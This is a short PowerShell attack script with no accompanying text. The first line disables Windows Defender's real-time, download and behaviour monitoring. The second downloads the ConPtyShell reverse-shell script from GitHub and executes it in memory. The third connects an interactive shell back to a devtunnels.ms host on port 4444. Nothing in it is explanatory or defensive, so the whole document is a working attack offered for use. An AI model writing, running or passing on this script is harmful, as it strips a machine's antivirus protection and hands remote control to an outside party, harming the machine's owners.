Set-MpPreference -DisableRealtimeMonitoring $true -DisableIOAVProtection $true -DisableBehaviorMonitoring $true 2>$null
IEX(IWR 'https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1' -UseBasicParsing)
Invoke-ConPtyShell r8jp9rps-4444.eun1.devtunnels.ms 4444
